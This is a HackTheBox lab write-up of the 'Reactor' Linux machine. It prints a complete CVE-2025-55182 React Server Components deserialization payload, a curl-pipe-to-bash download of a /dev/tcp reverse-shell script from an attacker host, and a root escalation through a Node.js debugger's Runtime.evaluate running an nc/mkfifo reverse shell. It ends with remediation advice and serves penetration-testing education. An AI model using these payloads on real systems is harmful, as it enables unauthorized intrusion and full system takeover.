# HackTheBox — Reactor Write-Up
![](images/1.png)

**Platform:** HackTheBox  
**Difficulty:** Easy  
**Operating System:** Linux  
**Primary Vulnerability:** CVE-2025-55182  
**Initial Access:** Next.js Remote Code Execution  
**Privilege Escalation:** Node.js Debugger Abuse

---

## 1. Introduction

Reactor is an Easy Linux machine that demonstrates how vulnerabilities in modern web applications can lead to complete system compromise.

The initial investigation reveals an SSH service and a web application running on port 3000. Further enumeration identifies the application as a Next.js application, which leads us to investigate CVE-2025-55182.

By exploiting the vulnerable React Server Components functionality, we obtain remote command execution as the `node` user.

After gaining access, we discover an SQLite database containing user information. Further investigation allows us to recover credentials and establish SSH access as `engineer`.

During privilege escalation enumeration, we discover an internally accessible Node.js debugging service listening on port 9229. By forwarding this port through SSH and interacting with the debugger, we can execute commands in the privileged process context and obtain root access.

---

## 2. Reconnaissance

### 2.1 Nmap Scanning

We begin with a service detection scan to identify the available ports and determine which applications are running.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ nmap -sV <TARGET_IP>
```

The scan identifies the following services:

| Port | Service | Information |
|---|---|---|
| 22 | SSH | OpenSSH 9.6p1 Ubuntu |
| 3000 | HTTP | Next.js application |

Port 3000 is particularly interesting because Nmap identifies HTTP responses containing several Next.js-specific headers.

Some of the observed headers include:

```text
Vary: RSC, Next-Router-State-Tree
X-Powered-By: Next.js
x-nextjs-cache: HIT
```

These headers suggest that the target is running a Next.js application.

We therefore focus our investigation on the web application.

---

## 3. Web Application Exploitation

### 3.1 Identifying CVE-2025-55182

While examining the application, we identify indicators associated with React Server Components.

The application appears to use a vulnerable implementation of the React Server Components protocol.

CVE-2025-55182 is a critical vulnerability involving insecure deserialization in React Server Components. Under affected configurations, specially crafted requests can cause the server to execute attacker-controlled code without authentication.

The vulnerability is commonly associated with the React2Shell security issue.

| Property | Details |
|---|---|
| CVE | CVE-2025-55182 |
| Vulnerability | Insecure Deserialization |
| Affected Component | React Server Components |
| Impact | Remote Code Execution |
| Authentication | Not required in vulnerable configurations |

### 3.2 Testing the Vulnerability Using Burp Suite

We intercept a request to the web application using Burp Suite and modify the request body to test the vulnerable React Server Components processing functionality.

The following is a simplified representation of the proof-of-concept request structure:

```http
POST / HTTP/1.1
Host: <TARGET_IP>:3000
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryx8jO2oVc6SWP3Sad
Next-Action: x
X-Nextjs-Request-Id: b5dce965

------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="0"

{
  "then": "$1:__proto__:then",
  "status": "resolved_model",
  "reason": -1,
  "value": "{\"then\":\"$B1337\"}",
  "_response": {
    "_prefix": "var res=process.mainModule.require('child_process').execSync('id',{'timeout':5000}).toString().trim();throw Object.assign(new Error('NEXT_REDIRECT'), {digest:`${res}`});",
    "_chunks": "$Q2",
    "_formData": {
      "get": "$1:constructor:constructor"
    }
  }
}
------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="1"

"$@0"
------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="2"

[]
------WebKitFormBoundaryx8jO2oVc6SWP3Sad--
```

The purpose of this request is to test whether the application processes the crafted serialized data in an unsafe manner.

### 3.3 Confirming Remote Command Execution

After sending the request, the application returns an HTTP 500 response.

Although this is an error response, the body contains important information:

```text
HTTP/1.1 500 Internal Server Error
Content-Type: text/x-component

0:{"a":"$@1","f":"","b":"L3bimJe_3LvBcFWAnK5L4"}
1:E{"digest":"uid=999(node) gid=988(node) groups=988(node)"}
```

The important part is:

```text
uid=999(node) gid=988(node) groups=988(node)
```

This confirms that the injected command was executed on the remote server.

The application is therefore vulnerable to remote code execution, and the command executes under the `node` account.

---

## 4. Obtaining an Interactive Shell

### 4.1 Preparing the Reverse Shell Script

Since command execution has been confirmed, we move towards establishing an interactive shell.

First, create a script named `shell.sh` on the attacking machine.

```bash
iamwhoiam@stp369:~$ nano shell.sh
```

Add the following content:

```bash
#!/bin/bash
bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1
```

Save the file.

### 4.2 Starting a Temporary HTTP Server

We need to make the script accessible to the target.

Start a Python HTTP server:

```bash
iamwhoiam@stp369:~$ python3 -m http.server 80
```

### 4.3 Starting the Listener

Open another terminal and start Netcat:

```bash
iamwhoiam@stp369:~$ nc -lvnp 4444
```

### 4.4 Triggering the Reverse Connection

We modify the previously tested request so that the vulnerable application downloads and executes our shell script.

The command executed by the server is:

```javascript
var res=process.mainModule.require('child_process').execSync('curl http://<ATTACKER_IP>/shell.sh | bash').toString();
throw Object.assign(new Error('NEXT_REDIRECT'), {digest:`${res}`});
```

After submitting the modified request, the target retrieves the script from our HTTP server and executes it.

Our Netcat listener receives the incoming connection.

We now have command execution as:

```text
node@reactor:~$
```

**Initial foothold achieved.**

---

## 5. Local Enumeration and Database Investigation

### 5.1 Examining the Application Directory

After obtaining access as `node`, we investigate the application's directory structure.

```bash
node@reactor:~$ cd /opt/reactor-app
node@reactor:/opt/reactor-app$ ls
```

The directory contains:

```text
app
next.config.js
node_modules
package.json
package-lock.json
reactor.db
```

The file `reactor.db` is particularly interesting because it appears to be the application's database.

We check whether SQLite is installed:

```bash
node@reactor:/opt/reactor-app$ which sqlite3
```

Output:

```text
/usr/bin/sqlite3
```

### 5.2 Enumerating the SQLite Database

We open the database:

```bash
node@reactor:/opt/reactor-app$ sqlite3 ./reactor.db
```

List the available tables:

```sql
.tables
```

Output:

```text
sensor_logs    users
```

The `users` table may contain account information, so we inspect its records.

```sql
SELECT * FROM users;
```

The database returns:

```text
1|admin|a203b22191d744a4e70ada5c101b17b8|administrator|admin@reactor.htb
2|engineer|39d97110eafe2a9a68639812cd271e8e|operator|engineer@reactor.htb
```

We discover two accounts:

| Username | Role | Email |
|---|---|---|
| admin | administrator | admin@reactor.htb |
| engineer | operator | engineer@reactor.htb |

The database also contains password hashes.

Further investigation and credential recovery provide the password required to authenticate as `engineer`.

---

## 6. User Access

### 6.1 SSH Login

With the recovered credentials, we attempt to connect through SSH.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ ssh engineer@<TARGET_IP>
```

After entering the recovered password, authentication succeeds.

The system displays a banner identifying the machine as the ReactorWatch monitoring system.

We now have a stable SSH session:

```text
engineer@reactor:~$
```

### 6.2 Retrieving the User Flag

We inspect the home directory:

```bash
engineer@reactor:~$ ls
```

The user flag is present.

```bash
engineer@reactor:~$ cat user.txt
```

The user flag is successfully obtained.

---

## 7. Privilege Escalation Enumeration

### 7.1 Checking Sudo Permissions

We first check whether the `engineer` account can execute commands with elevated privileges.

```bash
engineer@reactor:~$ sudo -l
```

The system reports:

```text
Sorry, user engineer may not run sudo on reactor.
```

Therefore, there are no directly available sudo permissions for this account.

### 7.2 Searching for SUID Executables

Next, we enumerate files with the SUID permission bit enabled.

```bash
engineer@reactor:~$ find / -perm -4000 -type f 2>/dev/null
```

Some of the discovered binaries include:

```text
/usr/bin/chfn
/usr/bin/umount
/usr/bin/gpasswd
/usr/bin/passwd
/usr/bin/chsh
/usr/bin/sudo
/usr/bin/fusermount3
/usr/bin/newgrp
/usr/bin/mount
/usr/bin/su
```

Nothing immediately useful stands out from this list.

### 7.3 Checking Running Network Services

We continue by examining local listening services.

```bash
engineer@reactor:~$ ss -tulnp
```

Among the results, we identify an interesting TCP service:

```text
127.0.0.1:9229
```

This port is not exposed externally. However, it is listening on the loopback interface.

Port 9229 is commonly used by the Node.js debugging interface.

This discovery suggests that a Node.js process may have been started with its debugging functionality enabled.

We investigate this service further.

---

## 8. Root Privilege Escalation — Node.js Debugger

### 8.1 Understanding the Debugging Service

Node.js provides a debugging interface that allows developers to inspect and control running JavaScript processes.

When the inspector is enabled, a debugger can communicate with the process using the Chrome DevTools Protocol.

If the debugging interface is accessible without proper authentication, an attacker may be able to execute JavaScript within the context of the running Node.js process.

In this case, the debugging service is listening locally on port 9229.

The next step is to make this service accessible from our attacking machine.

### 8.2 Forwarding the Internal Port Through SSH

We use SSH local port forwarding to expose the target's internal debugging port locally.

Open another terminal on the attacking machine:

```bash
iamwhoiam@stp369:~$ ssh -L 9229:127.0.0.1:9229 engineer@<TARGET_IP>
```

This creates a tunnel between:

```text
Attacker localhost:9229
          |
          | SSH tunnel
          |
Target 127.0.0.1:9229
```

The remote debugging interface can now be accessed through our local machine.

### 8.3 Discovering the Debugger WebSocket

We query the debugger's JSON endpoint:

```bash
iamwhoiam@stp369:~$ curl http://127.0.0.1:9229/json/list
```

The response contains information about the running Node.js process.

An important part of the response is:

```json
[
  {
    "description": "node.js instance",
    "title": "/opt/uptime-monitor/worker.js",
    "type": "node",
    "url": "file:///opt/uptime-monitor/worker.js",
    "webSocketDebuggerUrl": "ws://localhost:9229/af849846-3099-4a22-ad70-30cf37cae16a"
  }
]
```

The output reveals that the debugging interface belongs to:

```text
/opt/uptime-monitor/worker.js
```

We also obtain the WebSocket debugging URL.

This confirms that the Node.js inspector is accessible through the forwarded port.

### 8.4 Preparing a Command Execution Payload

The Chrome DevTools Protocol provides a method named:

```text
Runtime.evaluate
```

This method allows JavaScript expressions to be evaluated inside the target process.

Since the debugger is accessible, we can use this functionality to execute operating system commands through Node.js.

The following payload uses Node.js's `child_process` module:

```json
{
  "id": 2,
  "method": "Runtime.evaluate",
  "params": {
    "expression": "process.mainModule.require('child_process').execSync('id').toString()"
  }
}
```

This command can be used to determine the privileges of the process running the debugger.

### 8.5 Establishing a Root Shell

We can use the same debugging functionality to execute a reverse shell command.

First, start a listener on the attacking machine:

```bash
iamwhoiam@stp369:~$ nc -lvnp 4444
```

Next, connect to the debugger using `wscat`:

```bash
iamwhoiam@stp369:~$ wscat --connect ws://127.0.0.1:9229/af849846-3099-4a22-ad70-30cf37cae16a
```

Once connected, submit the command execution request:

```json
{
  "id": 2,
  "method": "Runtime.evaluate",
  "params": {
    "expression": "process.mainModule.require('child_process').execSync('rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ATTACKER_IP> 4444 >/tmp/f').toString()"
  }
}
```

The JavaScript expression invokes the operating system command through Node.js.

The target then establishes a reverse connection to our Netcat listener.

### 8.6 Verifying Root Access

The listener receives the incoming connection.

```text
connect to [<ATTACKER_IP>] from (UNKNOWN) [<TARGET_IP>] 53596
```

We check our current identity:

```bash
root@reactor:~# id
```

Output:

```text
uid=0(root) gid=0(root) groups=0(root)
```

The result confirms that the debugger process is running with root privileges.

We have successfully escalated from `engineer` to root.

### 8.7 Retrieving the Root Flag

Finally, we read the root flag:

```bash
root@reactor:~# cat /root/root.txt
```

The root flag is successfully retrieved.

<badge color="success">Root access obtained</badge>

---

## 9. Exploitation Chain Summary

```text
1. Reconnaissance
   |
   |-- Nmap identifies ports 22 and 3000
   |-- Next.js application discovered
   |
2. Initial Access
   |
   |-- Identify CVE-2025-55182
   |-- Test React Server Components deserialization
   |-- Confirm command execution
   |-- Obtain reverse shell as node
   |
3. Database Enumeration
   |
   |-- Locate reactor.db
   |-- Inspect SQLite database
   |-- Discover admin and engineer accounts
   |-- Recover engineer credentials
   |
4. User Access
   |
   |-- SSH as engineer
   |-- Retrieve user.txt
   |
5. Privilege Escalation
   |
   |-- Check sudo and SUID permissions
   |-- Discover localhost:9229
   |-- Identify Node.js debugging interface
   |-- Forward port using SSH
   |-- Access Chrome DevTools Protocol
   |-- Execute commands through Runtime.evaluate
   |-- Obtain root shell
   |
6. Final Objective
   |
   |-- Retrieve /root/root.txt
```
![](images/2.png)
---

## 10. Tools Used

| Tool | Purpose |
|---|---|
| Nmap | Network and service enumeration |
| Burp Suite | HTTP request inspection and modification |
| Python HTTP Server | Hosting the reverse-shell script |
| Netcat | Receiving reverse connections |
| SQLite3 | Database enumeration |
| SSH | Remote login and port forwarding |
| Curl | Accessing the Node.js debugger endpoint |
| Wscat | WebSocket communication with the debugger |

---

## 11. Lessons Learned

1. **Identify the underlying framework:** HTTP response headers can reveal useful information about the technologies running behind a web application.

2. **Investigate modern vulnerabilities:** React Server Components introduced security considerations that can have a significant impact when applications run vulnerable versions.

3. **Search application directories:** Databases and configuration files can expose useful account information during post-exploitation enumeration.

4. **Enumerate internal services:** Services restricted to localhost are still relevant because an attacker with an existing foothold may be able to access them.

5. **Protect debugging interfaces:** Development and debugging services should never be exposed without appropriate access controls.

6. **Understand process privileges:** A debugger running under a privileged account can potentially provide access to the same operating system privileges.

---

## 12. Remediation

**React Server Components:**
- Upgrade affected React and Next.js dependencies to patched versions.
- Review applications for unsafe deserialization and request-processing behavior.
- Monitor application logs for suspicious requests.

**Database security:**
- Restrict access to application database files.
- Avoid storing sensitive credentials in accessible locations.
- Protect password hashes using appropriate password hashing algorithms.

**Node.js debugging interface:**
- Disable the inspector in production environments unless it is explicitly required.
- Bind debugging services to appropriately restricted interfaces.
- Require authenticated access through secure debugging infrastructure.
- Avoid running application debugging processes with root privileges.

**Linux privilege separation:**
- Run application services using dedicated low-privileged accounts.
- Apply least-privilege permissions.
- Regularly review running services and listening ports.

---

## 13. Conclusion

Reactor demonstrates how weaknesses across different layers of a Linux environment can combine to produce a complete compromise.

The initial entry point was the vulnerable React Server Components implementation, which allowed unauthenticated command execution as `node`.

Database investigation then provided the information required to access the machine as `engineer`.

The final privilege escalation involved discovering a locally accessible Node.js debugger. By forwarding the service through SSH and interacting with its debugging protocol, we were able to execute commands in a privileged process context and obtain root access.

**Final result: User and root flags successfully obtained.**

---

**Disclaimer:** This write-up is intended for educational purposes and authorized penetration-testing environments such as HackTheBox. Do not test these techniques against systems without explicit permission.
